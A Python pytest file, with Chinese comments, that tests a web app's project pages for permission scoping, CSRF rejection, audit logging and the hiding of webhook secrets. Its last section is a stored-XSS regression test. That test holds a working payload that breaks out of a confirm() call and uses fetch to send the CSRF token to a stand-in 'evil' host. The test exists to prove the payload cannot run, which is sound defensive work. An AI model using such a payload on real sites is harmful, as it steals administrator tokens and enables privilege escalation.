# tests/test_server_web_projects.py
"""项目页面：``/projects``（列表 + 新建）与 ``/projects/{project_id}``（详情 + 改名 + 启停 + webhook + 删除）。

本模块是 S2 第一批**真实业务页面**，也是 ``deps.require_project`` 第一次被真正使用。
三条口径与 ``test_server_project_capability.py`` / ``test_server_web_admin_users.py`` 一致：

- 无能力 / 越权 → 统一 **404**（HTML 页，不暴露"存在但无权"）；越权与不存在的 slug **字节一致**
  （无存在性 oracle）；
- 表单内容不合法 → **200** 原地重渲染 + 中文 error（CSRF 才 400）；
- 成功 → **303**。

**权限（Task 10 表）**：看列表=登录即可（按 scope 过滤）；看详情=``VIEW_REPORTS``；
改名/改 customer/note、启停、webhook=``EDIT_PROJECT``；**新建/删除=全局 ``MANAGE_PROJECTS``**
（只有超管有）——这是 Task 5 评审的前向验收，非超管 POST 必须 404 且**零副作用**。

**密文**：webhook 只显示「已设置 / 未设置 / 密钥不可读」，明文（以及恰好等于状态文案的
"真口令"）永不回显。
"""

from __future__ import annotations

import html
import re

import pytest

pytest.importorskip("fastapi")
pytest.importorskip("httpx")

from markupsafe import escape as html_escape  # noqa: E402

from iims_server.core import auth as core_auth  # noqa: E402
from iims_server.core import config as core_config  # noqa: E402
from iims_server.core import projects as core_projects  # noqa: E402
from iims_server import db, paths, secretstore  # noqa: E402
from iims_server.dao import memberships as grants  # noqa: E402
from iims_server.dao import projects as projects_dao  # noqa: E402
from iims_server.dao import users as users_dao  # noqa: E402
from iims_server.dao.scope import all_scope  # noqa: E402
from tests.conftest import extract_csrf  # noqa: E402

PASSWORD = "Secret123456"
#: 一个长得像真 webhook 的串：页面/审计/日志里都不许出现它
WEBHOOK_URL = "https://open.feishu.cn/open-apis/bot/v2/hook/plain-secret-token-42"

#: 16 个导航入口复选框全勾选（2026-12-07 需求变更后 POST /projects/{slug} 需带全部
#: module_* 字段；不带 = 全关，会被「至少保留一个导航入口」拒绝）。这些测试的语义
#: 是"改元数据"，与导航开关无关，所以全勾（保持默认）。
_ALL_MODULES_ON = {
    f"module_{key.replace('-', '_')}": "1"
    for key in projects_dao.PROJECT_NAV_MODULES
}


# ---------- 夹具与助手 ----------


@pytest.fixture
def world(server_app, server_admin):
    """两用户两项目（超管 ``root`` 由 conftest 的 ``server_admin`` 另建）：

    - ``alice`` 是 ``alpha`` 的**项目管理员**（有 EDIT_PROJECT，但没有全局 MANAGE_PROJECTS）；
    - ``bob`` 是 ``beta`` 的只读访客（只能看）。

    ``alice`` 刻意**不**在 ``beta`` 里：越权用例才能同时覆盖"没授权"与"有授权但角色不够"
    两种失败（后者见 ``test_viewer_cannot_edit`` 用 bob）。
    """
    conn = db.connect(paths.db_file())
    record = core_auth.make_password_record(PASSWORD)
    alice = users_dao.create(conn, username="alice", password_record=record)
    bob = users_dao.create(conn, username="bob", password_record=record)
    alpha = projects_dao.create(all_scope(), conn, name="甲项目")
    beta = projects_dao.create(all_scope(), conn, name="乙项目")
    grants.grant(conn, user_id=alice.id, project_id=alpha.slug, role_code="project_admin")
    grants.grant(conn, user_id=bob.id, project_id=beta.slug, role_code="viewer")
    conn.close()
    return {"alice": alice, "bob": bob, "alpha": alpha.slug, "beta": beta.slug}


def _login_as(client, username: str, password: str) -> None:
    """在同一个 client 上换身份（重新登录会覆盖会话 cookie）。"""
    token = extract_csrf(client.get("/login").text)
    response = client.post(
        "/login",
        data={"username": username, "password": password, "csrf_token": token, "next": "/"},
        follow_redirects=False,
    )
    assert response.status_code == 303, response.text


def _csrf(client, path: str = "/me") -> str:
    """当前会话的有效 CSRF（从页面隐藏域取，与真实浏览器提交的值同源）。"""
    return extract_csrf(client.get(path).text)


def _project_snapshot() -> tuple:
    """`project` 表 / ``projects.json`` / 磁盘项目目录三处的全量快照。

    "非超管 POST 零副作用"要的是**三处都不动**：DAO 的 ``create`` 会先写 json 再插表
    （半失败自愈方向），只查表会漏掉"json 被写脏"。
    """
    conn = db.connect(paths.db_file())
    rows = [
        tuple(row)
        for row in conn.execute(
            "SELECT slug, name, project_id, enabled FROM project ORDER BY slug"
        ).fetchall()
    ]
    conn.close()
    json_text = (core_config.DATA_DIR / core_projects.PROJECTS_FILENAME).read_text(
        encoding="utf-8"
    )
    dirs = sorted(p.name for p in core_projects.projects_root().iterdir() if p.is_dir())
    return (rows, json_text, dirs)


def _audit_actions() -> list[str]:
    conn = db.connect(paths.db_file())
    rows = conn.execute("SELECT action FROM audit_log ORDER BY id").fetchall()
    conn.close()
    return [row["action"] for row in rows]


def _slug_of(name: str) -> str:
    conn = db.connect(paths.db_file())
    row = conn.execute("SELECT slug FROM project WHERE name = ?", (name,)).fetchone()
    conn.close()
    assert row is not None, f"库里没有名为 {name!r} 的项目"
    return row["slug"]


def _detail(client, slug: str, **kwargs):
    return client.get(f"/projects/{slug}", **kwargs)


# ---------- 1. 列表按 scope 过滤 ----------


def test_projects_list_only_contains_my_projects(server_client, world):
    """两用户两项目：各自只看到自己被授权的项目（S1 出口标准在 S2 新页面上的延续）。

    反向断言（bob 看不到甲）同样重要：只测一半时，"列表恒为空"也会绿。
    """
    _login_as(server_client, "alice", PASSWORD)
    alice_page = server_client.get("/projects")
    assert alice_page.status_code == 200
    assert "甲项目" in alice_page.text
    assert "乙项目" not in alice_page.text
    # 我的角色列：项目管理员（不是"超级管理员"）
    assert "项目管理员" in alice_page.text
    # 新建表单只对超管渲染（服务端仍然校验，见第 5 条）
    assert "新建项目" not in alice_page.text

    _login_as(server_client, "bob", PASSWORD)
    bob_page = server_client.get("/projects")
    assert bob_page.status_code == 200
    assert "乙项目" in bob_page.text
    assert "甲项目" not in bob_page.text
    assert "只读访客" in bob_page.text


def test_superadmin_list_shows_all_projects_and_create_form(server_client, world, server_admin, login):
    """超管：全部项目 + 「超级管理员」角色 + 新建表单；非超管没有新建表单（上一条已断言）。"""
    admin, password = server_admin
    login(admin.username, password)
    page = server_client.get("/projects")
    assert page.status_code == 200
    assert "甲项目" in page.text and "乙项目" in page.text
    assert "超级管理员" in page.text
    assert "新建项目" in page.text


# ---------- 2. 项目管理员：自己的项目能进、能改（反向：不能误 404） ----------


def test_project_admin_can_see_and_edit_own_project(server_client, world):
    """**反向断言：不能被误 404**——``require_project`` 若拿不到路径里的 ``project_id``
    （或退化成全局 ``require``），项目管理员会被自己的项目挡在门外。
    """
    _login_as(server_client, "alice", PASSWORD)
    detail = _detail(server_client, world["alpha"])
    assert detail.status_code == 200
    assert "甲项目" in detail.text
    # 详情页有编辑表单（体验层；权限仍由路由重校验）
    assert 'action="/projects/%s"' % world["alpha"] in detail.text

    response = server_client.post(
        f"/projects/{world['alpha']}",
        data={
            "csrf_token": _csrf(server_client),
            "name": "甲项目（改名）",
            "customer": "客户甲",
            "note": "备注甲",
            "enabled": "1",
            **_ALL_MODULES_ON,
        },
        follow_redirects=False,
    )
    assert response.status_code == 303
    assert response.headers["location"] == f"/projects/{world['alpha']}"
    assert "甲项目（改名）" in _detail(server_client, world["alpha"]).text
    assert "客户甲" in _detail(server_client, world["alpha"]).text


# ---------- 3. 只读访客：GET 200 / POST 404 ----------


def test_viewer_cannot_edit(server_client, world):
    """``viewer`` 有 VIEW_REPORTS（GET 200）但没有 EDIT_PROJECT（POST 404，含 webhook）。"""
    _login_as(server_client, "bob", PASSWORD)
    assert _detail(server_client, world["beta"]).status_code == 200

    token = _csrf(server_client)
    for url in (
        f"/projects/{world['beta']}",
        f"/projects/{world['beta']}/webhook",
    ):
        response = server_client.post(
            url, data={"csrf_token": token, "name": "x", "webhook": "x"}, follow_redirects=False
        )
        assert response.status_code == 404, f"{url} 没被能力拦下"

    # 零副作用：名字没变
    conn = db.connect(paths.db_file())
    row = conn.execute("SELECT name FROM project WHERE slug = ?", (world["beta"],)).fetchone()
    conn.close()
    assert row["name"] == "乙项目"


# ---------- 4. 非成员：404，且与不存在字节一致 ----------


def test_non_member_gets_404(server_client, world):
    """无授权者看别人的项目 → 404；与"根本不存在的 slug"**响应字节相同**（无存在性 oracle）。"""
    _login_as(server_client, "alice", PASSWORD)
    unauthorized = _detail(server_client, world["beta"])
    missing = _detail(server_client, "no-such-slug-at-all")
    assert unauthorized.status_code == missing.status_code == 404
    assert unauthorized.text == missing.text
    assert unauthorized.headers["content-type"].startswith("text/html")
    # 不泄露项目名
    assert "乙项目" not in unauthorized.text


# ---------- 5. 新建 / 删除：全局能力 MANAGE_PROJECTS ----------


def test_only_superadmin_can_create_and_delete_project(server_client, world, server_admin, login):
    """**Task 5 评审的前向验收**：``create`` 完全忽略 scope、``delete`` 只做项目级可见性，
    所以"新建/删除"的安全性**全**在全局能力 ``MANAGE_PROJECTS`` 上。

    非超管（这里用**对自己的项目有 EDIT_PROJECT 的项目管理员**，比"无授权用户"更强）
    POST → 404 且库/json/目录三处快照不变；超管 → 303 且真的生效。
    """
    _login_as(server_client, "alice", PASSWORD)
    before = _project_snapshot()
    token = _csrf(server_client)

    created = server_client.post(
        "/projects",
        data={"csrf_token": token, "name": "偷偷建的项目", "customer": "", "note": ""},
        follow_redirects=False,
    )
    assert created.status_code == 404
    assert _project_snapshot() == before

    deleted = server_client.post(
        f"/projects/{world['alpha']}/delete",
        data={"csrf_token": token},
        follow_redirects=False,
    )
    assert deleted.status_code == 404
    assert _project_snapshot() == before
    assert "甲项目" in server_client.get("/projects").text  # 项目还在

    admin, password = server_admin
    login(admin.username, password)
    token = _csrf(server_client)
    created = server_client.post(
        "/projects",
        data={"csrf_token": token, "name": "新项目", "customer": "客户新", "note": ""},
        follow_redirects=False,
    )
    assert created.status_code == 303
    assert created.headers["location"] == "/projects"
    new_slug = _slug_of("新项目")
    assert "新项目" in server_client.get("/projects").text

    deleted = server_client.post(
        f"/projects/{new_slug}/delete",
        data={"csrf_token": token, "delete_reports": ""},
        follow_redirects=False,
    )
    assert deleted.status_code == 303
    assert deleted.headers["location"] == "/projects"
    conn = db.connect(paths.db_file())
    assert conn.execute("SELECT 1 FROM project WHERE slug = ?", (new_slug,)).fetchone() is None
    conn.close()
    assert "新项目" not in server_client.get("/projects").text


def test_project_admin_sees_no_delete_form_but_superadmin_does(
    server_client, world, server_admin, login
):
    """危险操作（删除项目）只对 ``MANAGE_PROJECTS`` 的持有者渲染——**两个方向都钉**。

    - 项目管理员（对自己的项目有 ``EDIT_PROJECT``、**没有** ``MANAGE_PROJECTS``）→ 没有删除表单，
      页面上连 ``confirm`` 都不该出现（有它就有"注入进 JS 字符串"的温床）；
    - 超管 → 有删除表单。

    **F4 说明（诚实）**：``can_manage`` 已从 ``user.is_superadmin`` 改成
    ``rbac.Capability.MANAGE_PROJECTS in capabilities``（渲染门槛与路由门槛同源、与 ``base.html``
    的导航口径一致）。但**今天两者等价**，且 `rbac.can()` 对全局能力一律只认超管
    （``GLOBAL_CAPABILITIES`` 短路），所以这条用例**无法**用"改回 is_superadmin"证红——它钉的是
    可观察行为（管理员看不到、超管看得到），F4 的结构性收益要等"第二个持有者"出现才可判别。
    """
    _login_as(server_client, "alice", PASSWORD)
    alice_page = _detail(server_client, world["alpha"])
    assert alice_page.status_code == 200
    assert f'action="/projects/{world["alpha"]}/delete"' not in alice_page.text
    # 项目管理员不应看到删除项目的专属内容（SMTP 卡片的"危险操作"是合法的，不能用通用词判定）
    assert "确定删除该项目？" not in alice_page.text
    assert ">删除项目</button>" not in alice_page.text
    # 项目管理员不应看到删除相关的 confirm()；SMTP 清空配置的 confirm() 是静态文案，允许存在
    delete_confirms = [arg for arg in _confirm_arguments(alice_page.text) if "删除" in arg or "delete" in arg.lower()]
    assert delete_confirms == [], f"项目管理员不应看到删除相关的 confirm：{delete_confirms}"

    admin, password = server_admin
    login(admin.username, password)
    root_page = _detail(server_client, world["alpha"])
    assert f'action="/projects/{world["alpha"]}/delete"' in root_page.text
    assert "确定删除该项目？" in root_page.text
    assert _confirm_arguments(root_page.text)


# ---------- 6. 新建表单校验：200 + 中文 ----------


def test_create_project_form_validation_returns_200_with_chinese_error(
    server_client, world, server_admin, login
):
    """空名 / 重名 / 已占用 slug：**200 重渲染** + 中文 error，不建任何东西。"""
    admin, password = server_admin
    login(admin.username, password)
    token = _csrf(server_client)

    def post(**fields):
        return server_client.post(
            "/projects",
            data={"csrf_token": token, "customer": "", "note": "", **fields},
            follow_redirects=False,
        )

    blank = post(name="   ")
    assert blank.status_code == 200
    assert "项目名称不能为空" in blank.text

    duplicate = post(name="甲项目")
    assert duplicate.status_code == 200
    assert "项目名称已存在" in duplicate.text

    occupied = post(name="另一个项目", slug=world["alpha"])
    assert occupied.status_code == 200
    assert "项目标识已存在" in occupied.text

    # 三次都失败 ⇒ 一个新项目都没建（列表仍只有夹具建的两个）
    conn = db.connect(paths.db_file())
    names = sorted(row["name"] for row in conn.execute("SELECT name FROM project").fetchall())
    conn.close()
    assert names == ["乙项目", "甲项目"]


# ---------- 7. 改名保 slug 与 project_id ----------


def test_rename_keeps_slug_and_project_id(server_client, world):
    """端到端：改名后 URL（slug）不变、``project_id`` 不变（配置包导入靠它识别同一项目）。"""
    conn = db.connect(paths.db_file())
    before = conn.execute(
        "SELECT project_id FROM project WHERE slug = ?", (world["alpha"],)
    ).fetchone()["project_id"]
    conn.close()

    _login_as(server_client, "alice", PASSWORD)
    response = server_client.post(
        f"/projects/{world['alpha']}",
        data={
            "csrf_token": _csrf(server_client),
            "name": "改名后的甲",
            "enabled": "1",
            **_ALL_MODULES_ON,
        },
        follow_redirects=False,
    )
    assert response.status_code == 303
    # slug 不变 ⇒ 同一个 URL 仍然能打开
    detail = _detail(server_client, world["alpha"])
    assert detail.status_code == 200
    assert "改名后的甲" in detail.text

    conn = db.connect(paths.db_file())
    after = conn.execute(
        "SELECT slug, project_id FROM project WHERE slug = ?", (world["alpha"],)
    ).fetchone()
    conn.close()
    assert after["project_id"] == before
    assert after["slug"] == world["alpha"]


# ---------- 8. webhook 永不回显 ----------


def test_webhook_is_never_echoed(server_client, world):
    """设置一个真 webhook → 页面只出现「已设置」，响应体里搜不到明文串。"""
    _login_as(server_client, "alice", PASSWORD)
    response = server_client.post(
        f"/projects/{world['alpha']}/webhook",
        data={"csrf_token": _csrf(server_client), "webhook": WEBHOOK_URL},
        follow_redirects=False,
    )
    assert response.status_code == 303
    assert WEBHOOK_URL not in response.text

    detail = _detail(server_client, world["alpha"])
    assert detail.status_code == 200
    assert "已设置" in detail.text
    assert WEBHOOK_URL not in detail.text


def test_webhook_send_failure_does_not_echo_exception(server_client, world, monkeypatch):
    """测试通知失败时，底层异常中的 webhook token 不能进入页面。"""
    from iims_server import notify

    _login_as(server_client, "alice", PASSWORD)
    token = _csrf(server_client)
    assert (
        server_client.post(
            f"/projects/{world['alpha']}/webhook",
            data={"csrf_token": token, "webhook": WEBHOOK_URL},
            follow_redirects=False,
        ).status_code
        == 303
    )

    def fail(_url, _text):
        raise RuntimeError("connection failed for /hook/plain-secret-token-42")

    monkeypatch.setattr(notify, "_send_feishu", fail)
    response = server_client.post(
        f"/projects/{world['alpha']}/webhook/test",
        data={"csrf_token": _csrf(server_client)},
    )
    assert response.status_code == 200
    assert "测试通知发送失败" in response.text
    assert "plain-secret-token-42" not in response.text


def test_webhook_test_reports_invalid_legacy_address_before_sending(
    server_client, world, monkeypatch,
):
    from iims_server import notify

    slug = world["alpha"]
    legacy_url = "https://open.feishu.cn/hook/legacy-secret-token"
    conn = db.connect(paths.db_file())
    try:
        projects_dao.set_webhook_enc(all_scope(), conn, slug, legacy_url)
    finally:
        conn.close()

    calls = []
    monkeypatch.setattr(notify, "_send_feishu", lambda *args: calls.append(args))
    _login_as(server_client, "alice", PASSWORD)
    response = server_client.post(
        f"/projects/{slug}/webhook/test",
        data={"csrf_token": _csrf(server_client)},
    )
    assert response.status_code == 200
    assert "Webhook 路径必须以 /open-apis/bot/v2/hook/ 开头" in response.text
    assert "legacy-secret-token" not in response.text
    assert calls == []


def test_wecom_send_failure_does_not_echo_exception(server_client, world, monkeypatch):
    """企业微信测试通知失败时也不能把异常内容带回页面。"""
    from iims_server import project_notify

    _login_as(server_client, "alice", PASSWORD)
    token = _csrf(server_client)
    wecom_url = "https://qyapi.weixin.qq.com/cgi-bin/webhook/send?key=test-secret-token"
    assert (
        server_client.post(
            f"/projects/{world['alpha']}/wecom-webhook",
            data={"csrf_token": token, "webhook": wecom_url},
            follow_redirects=False,
        ).status_code
        == 303
    )

    monkeypatch.setattr(
        project_notify,
        "decrypt_wecom_webhook",
        lambda *a, **kw: (wecom_url, ""),
    )
    from iims_server import wecom_notify

    def fail(_url, _content):
        raise RuntimeError("connection failed for test-secret-token")

    monkeypatch.setattr(wecom_notify, "send_wecom_webhook", fail)
    response = server_client.post(
        f"/projects/{world['alpha']}/wecom-webhook/test",
        data={"csrf_token": _csrf(server_client)},
    )
    assert response.status_code == 200
    assert "企业微信测试通知发送失败" in response.text
    assert "test-secret-token" not in response.text


# ---------- 9. 留空不修改 / 显式清空 ----------


def test_webhook_leaves_unchanged_when_blank_and_clears_when_explicit(server_client, world):
    """留空 = 不修改；勾「清空」= 置空。

    **只**与口令表单共享这个"形状"；值的处理刻意不同——webhook 是 URL 所以 strip 无害，
    口令**绝不** strip（空白可以是合法口令，见 Task 4/12）。
    """
    slug = world["alpha"]
    _login_as(server_client, "alice", PASSWORD)
    token = _csrf(server_client)
    assert (
        server_client.post(
            f"/projects/{slug}/webhook",
            data={"csrf_token": token, "webhook": WEBHOOK_URL},
            follow_redirects=False,
        ).status_code
        == 303
    )
    conn = db.connect(paths.db_file())
    stored = projects_dao.webhook_enc(all_scope(), conn, slug)
    conn.close()
    assert stored and stored != WEBHOOK_URL  # 库里是密文

    # 留空（浏览器把空的 password 输入照原样提交）→ 不修改
    assert (
        server_client.post(
            f"/projects/{slug}/webhook",
            data={"csrf_token": token, "webhook": ""},
            follow_redirects=False,
        ).status_code
        == 303
    )
    conn = db.connect(paths.db_file())
    assert projects_dao.webhook_enc(all_scope(), conn, slug) == stored
    conn.close()

    # 无效地址重渲染且保留原密文，不新增写操作审计。
    before = _audit_actions()
    legacy_url = "https://open.feishu.cn/hook/legacy-secret-token"
    invalid = server_client.post(
        f"/projects/{slug}/webhook",
        data={"csrf_token": token, "webhook": legacy_url},
        follow_redirects=False,
    )
    assert invalid.status_code == 200
    assert "Webhook 路径必须以 /open-apis/bot/v2/hook/ 开头" in invalid.text
    assert "legacy-secret-token" not in invalid.text
    assert _audit_actions() == before
    conn = db.connect(paths.db_file())
    assert projects_dao.webhook_enc(all_scope(), conn, slug) == stored
    conn.close()

    # 显式清空优先于输入框中的无效地址。
    assert (
        server_client.post(
            f"/projects/{slug}/webhook",
            data={"csrf_token": token, "webhook": legacy_url, "clear_webhook": "1"},
            follow_redirects=False,
        ).status_code
        == 303
    )
    conn = db.connect(paths.db_file())
    assert projects_dao.webhook_enc(all_scope(), conn, slug) == ""
    conn.close()
    assert "未设置" in _detail(server_client, slug).text


# ---------- 10. CSRF 400 ----------


def test_project_page_requires_csrf(server_client, world, server_admin, login):
    """POST 带错 token → **400**（不是 200、更不是 303），且没有任何写入。"""
    _login_as(server_client, "alice", PASSWORD)
    bad = server_client.post(
        f"/projects/{world['alpha']}",
        data={"csrf_token": "not-the-token", "name": "被 CSRF 挡下"},
        follow_redirects=False,
    )
    assert bad.status_code == 400

    admin, password = server_admin
    login(admin.username, password)
    before = _project_snapshot()
    for url, fields in (
        ("/projects", {"name": "CSRF 项目"}),
        (f"/projects/{world['alpha']}/webhook", {"webhook": WEBHOOK_URL}),
        (f"/projects/{world['alpha']}/delete", {}),
    ):
        response = server_client.post(
            url, data={"csrf_token": "not-the-token", **fields}, follow_redirects=False
        )
        assert response.status_code == 400, url
    assert _project_snapshot() == before


# ---------- 11. 四个写动作都有审计 ----------


def test_project_writes_are_audited(server_client, world, server_admin, login):
    """create / update / webhook / delete 各插一行；webhook 的 detail 里绝不放明文。"""
    _login_as(server_client, "alice", PASSWORD)
    token = _csrf(server_client)
    assert (
        server_client.post(
            f"/projects/{world['alpha']}",
            data={
                "csrf_token": token,
                "name": "甲项目改",
                "enabled": "1",
                **_ALL_MODULES_ON,
            },
            follow_redirects=False,
        ).status_code
        == 303
    )
    assert (
        server_client.post(
            f"/projects/{world['alpha']}/webhook",
            data={"csrf_token": token, "webhook": WEBHOOK_URL},
            follow_redirects=False,
        ).status_code
        == 303
    )

    admin, password = server_admin
    login(admin.username, password)
    token = _csrf(server_client)
    assert (
        server_client.post(
            "/projects",
            data={"csrf_token": token, "name": "审计项目", "customer": "", "note": ""},
            follow_redirects=False,
        ).status_code
        == 303
    )
    slug = _slug_of("审计项目")
    assert (
        server_client.post(
            f"/projects/{slug}/delete",
            data={"csrf_token": token},
            follow_redirects=False,
        ).status_code
        == 303
    )

    actions = _audit_actions()
    for action in ("create_project", "update_project", "set_project_webhook", "delete_project"):
        assert action in actions, f"缺少审计动作：{action}"

    conn = db.connect(paths.db_file())
    rows = conn.execute(
        "SELECT action, project_id, detail_json, ip FROM audit_log"
        " WHERE action IN ('create_project','update_project','set_project_webhook','delete_project')"
    ).fetchall()
    conn.close()
    assert rows
    for row in rows:
        # 项目作用域动作都要带 project_id；detail 里绝不出现 webhook 明文
        assert row["project_id"]
        # ip 必须真的写进去：忘了传 ip= 时它是空串（与 web_admin_users/web_admin_grants 同一收口点）。
        # TestClient 的对端名是 testclient；只断言"非空"会漏掉"传了但传错来源"的实现。
        assert row["ip"] == "testclient", row["action"]
        assert WEBHOOK_URL not in row["detail_json"]
    webhook_detail = next(
        row["detail_json"] for row in rows if row["action"] == "set_project_webhook"
    )
    assert "set" in webhook_detail


# ---------- 12. 停用项目可见但有标记 ----------


def test_disabled_project_is_visible_but_marked(server_client, world):
    """停用 = 调度不跑，不是"看不见"：列表里仍在，只是标注「停用」（规格 S4 语义）。"""
    slug = world["alpha"]
    _login_as(server_client, "alice", PASSWORD)
    # 不勾 enabled（浏览器不会送这个字段）→ 停用；导航入口保持全开（_ALL_MODULES_ON）
    response = server_client.post(
        f"/projects/{slug}",
        data={
            "csrf_token": _csrf(server_client),
            "name": "甲项目",
            **_ALL_MODULES_ON,
        },
        follow_redirects=False,
    )
    assert response.status_code == 303

    conn = db.connect(paths.db_file())
    enabled = conn.execute("SELECT enabled FROM project WHERE slug = ?", (slug,)).fetchone()[
        "enabled"
    ]
    conn.close()
    assert not enabled

    page = server_client.get("/projects")
    assert "甲项目" in page.text
    assert '<span class="fail-text">停用</span>' in page.text


# ---------- 附加：webhook 三态 ----------


def test_webhook_unreadable_when_key_missing(server_client, world):
    """密钥文件被删（或坏）：页面 **200** 且显示「密钥不可读」，绝不 500。

    路由必须**按调用时**读密钥文件（``secretstore.load_master_key()``），不能只用
    ``app.state.master_key``——后者在进程启动后就与磁盘脱钩，删文件也照样"解得开"。
    """
    slug = world["alpha"]
    _login_as(server_client, "alice", PASSWORD)
    assert (
        server_client.post(
            f"/projects/{slug}/webhook",
            data={"csrf_token": _csrf(server_client), "webhook": WEBHOOK_URL},
            follow_redirects=False,
        ).status_code
        == 303
    )
    paths.secret_key_file().unlink()

    detail = _detail(server_client, slug)
    assert detail.status_code == 200
    # 结构化的状态断言：只认状态格子里的文案，避免与页面说明文字撞车
    assert f'<span class="fail-text">{secretstore.KEY_UNREADABLE}</span>' in detail.text
    assert '<span class="ok-text">已设置</span>' not in detail.text
    assert WEBHOOK_URL not in detail.text


def test_webhook_write_with_missing_key_is_200_and_not_audited(server_client, world):
    """密钥文件缺失时**写** webhook：**200** + 中文可操作错误，且**不插审计**（没有动作发生）。

    与上一条（读）配对：读降级成「密钥不可读」，写则必须响亮拒绝——
    ``projects_dao.set_webhook_enc`` 抛 ``SecretKeyUnavailableError``，路由原地 200 重渲染，
    **绝不**退化成写一份谁也解不开的密文（那会把"加密失败"伪装成"用户没设置"）。
    审计在写**成功之后**才插（``audit_dao.record`` 在 return 之后），所以这里一行都不该多；
    `db` 里的密文也必须仍是空串。评审用探针验过这个行为，本用例把它固化。
    """
    slug = world["alpha"]
    _login_as(server_client, "alice", PASSWORD)
    token = _csrf(server_client)  # 取 token 要在删密钥之前（登录链路本身用内存里的 key）
    paths.secret_key_file().unlink()

    before = _audit_actions()
    response = server_client.post(
        f"/projects/{slug}/webhook",
        data={"csrf_token": token, "webhook": WEBHOOK_URL},
        follow_redirects=False,
    )
    assert response.status_code == 200, "密钥缺失时写 webhook 不能 500"
    assert "无法加密飞书 webhook" in response.text
    assert WEBHOOK_URL not in response.text
    assert _audit_actions() == before, "写失败就不该有审计行"

    conn = db.connect(paths.db_file())
    assert projects_dao.webhook_enc(all_scope(), conn, slug) == ""
    conn.close()


@pytest.mark.parametrize(
    "lookalike",
    [secretstore.NOT_SET, secretstore.KEY_UNREADABLE, secretstore.DECRYPT_FAILED],
)
def test_webhook_password_looking_like_the_status_text_still_shows_set(
    server_client, world, lookalike
):
    """**先判 ``ok``、再判原因**：旧配置中的明文碰巧等于状态文案时仍显示「已设置」。

    同样的值已不能通过表单写入。这里直接模拟旧版已经存下的密文。
    """
    slug = world["alpha"]
    conn = db.connect(paths.db_file())
    try:
        projects_dao.set_webhook_enc(all_scope(), conn, slug, lookalike)
    finally:
        conn.close()
    _login_as(server_client, "alice", PASSWORD)
    detail = _detail(server_client, slug)
    assert detail.status_code == 200
    assert '<span class="ok-text">已设置</span>' in detail.text
    # 只检查飞书卡片；企业微信卡片的默认「未设置」状态不属于本断言。
    feishu_card = detail.text.split("<h2>企业微信告警通知</h2>", 1)[0]
    assert f'<span class="fail-text">{lookalike}</span>' not in feishu_card
    assert lookalike not in feishu_card


def test_webhook_reason_is_not_confused_by_json_layout(server_client, world):
    """反向：真正"没设置"时不能因为别的原因显示成「已设置」（三态不是恒真）。"""
    _login_as(server_client, "alice", PASSWORD)
    detail = _detail(server_client, world["alpha"])
    assert detail.status_code == 200
    assert f'<span class="fail-text">{secretstore.NOT_SET}</span>' in detail.text
    assert '<span class="ok-text">已设置</span>' not in detail.text


# ---------- 13. 项目名绝不进内联 JS 字符串（存储型 XSS → 超管提权） ----------

#: 评审**实测复现**的绕过载荷（缩短版）。关键在开头的 `',` 落在 `confirm(…)` 的**实参位置**：
#: 它把 `fetch(…)` 变成 confirm 的第二个实参——实参在调用前求值，所以真的会执行；结尾的 `//`
#: 再把模板剩下的中文文案注释掉。`"` 与 `>` 是为覆盖 autoescape 的完整字符集：浏览器先按 HTML
#: 解析属性、**再**解码实体、最后才把值交给 JS 引擎，所以 `&#39;` 在 JS 里就是真引号，
#: 转义挡不住 JS 字符串逃逸。反例：`x'); alert(1); //` 落在 `return` 之后是**死代码**，不能当证据。
XSS_PAYLOAD = (
    "',fetch('//evil/?c='+document.querySelector('input[name=csrf_token]').value)//\"x>"
)

#: 所有合法的 confirm() 静态文案白名单（F1 守卫：JS 字符串实参只能是写死的字面量）。
#: 新增 confirm 时必须在此登记，否则守卫会红（刻意让开发者意识到"我加了新的 confirm"）。
ALLOWED_CONFIRM_LITERALS = {
    "确定删除该项目？该项目的检查项配置会一并删除。",
    "确定清空本项目的邮件通知配置？清空后不再发送邮件。",
}


def _confirm_arguments(page_text: str) -> list[str]:
    """页面里每个 ``confirm('…')`` 的**实参**（JS 字符串插值的落点），已按 HTML 实体解码。

    ``html.unescape`` 不能省：用转义后的原文断言会**漏判**——转义恰恰是让 payload 在属性里
    活下来、再在 JS 里变成真引号的原因。所以这里还原成 JS 引擎真正看到的字符串再比。
    """
    return [html.unescape(match) for match in re.findall(r"confirm\('([^']*)'\)", page_text)]


def test_project_name_is_never_interpolated_into_inline_js(
    server_client, world, server_admin, login
):
    """**存储型 XSS → 权限提升的回归**（评审实测复现，F1 修复轮）。

    真实链路：项目管理员改**自己**项目名为 ``XSS_PAYLOAD`` → 超管打开该项目详情页 →
    点「删除项目」→ payload 在**超管会话**里执行 → 读走 ``input[name=csrf_token]`` 外发 →
    攻击者拿到超管 CSRF 就能建/删用户、改授权。链路的第一环（改名）由 ``EDIT_PROJECT`` 放行，
    所以这是**任何项目管理员**都能种下的存储型注入，不是超管自伤。

    这里不起浏览器，只钉住注入的**必要条件**：项目名不得出现在内联 ``onsubmit`` 的 JS 字符串
    实参里。两层断言——
    ① 页面上必须真有 ``confirm('…')``（否则删除表单没渲染，用例会空跑通过）；
    ② 实参里不含 payload 的**任何字符**（修好的文案是纯中文，一个都不会撞）。
    """
    # 第一环：**项目管理员**（不是超管）改自己的项目名——证明名字是不受信输入
    _login_as(server_client, "alice", PASSWORD)
    renamed = server_client.post(
        f"/projects/{world['alpha']}",
        data={
            "csrf_token": _csrf(server_client),
            "name": XSS_PAYLOAD,
            "enabled": "1",
            **_ALL_MODULES_ON,
        },
        follow_redirects=False,
    )
    assert renamed.status_code == 303

    admin, password = server_admin
    login(admin.username, password)
    page = _detail(server_client, world["alpha"])
    assert page.status_code == 200
    # 删除表单仍然完好；名字照常显示在 <h1>（autoescape 后的文本位置）——可读性没丢
    assert 'action="/projects/%s/delete"' % world["alpha"] in page.text
    assert html_escape(XSS_PAYLOAD) in page.text

    arguments = _confirm_arguments(page.text)
    assert arguments, "详情页应渲染带 confirm 的删除表单（否则本用例空跑）"
    # 白名单守卫：JS 字符串实参只能是已知的静态文案（比"字符不重叠"更严格）
    assert set(arguments) <= ALLOWED_CONFIRM_LITERALS, (
        f"confirm 实参超出白名单：{set(arguments) - ALLOWED_CONFIRM_LITERALS}"
    )
    # 双重否定：payload 原样不得出现在页面任何位置
    assert XSS_PAYLOAD not in page.text, "XSS payload 原样出现在页面"
    # 项目名不得出现在任何 confirm 实参里（即使经过 HTML 转义）
    for argument in arguments:
        assert world["alpha"] not in argument, f"项目名进了 confirm 实参：{argument!r}"
        # 更直白的一层：JS 字符串里出现这些字符就说明属性被"逃逸"了
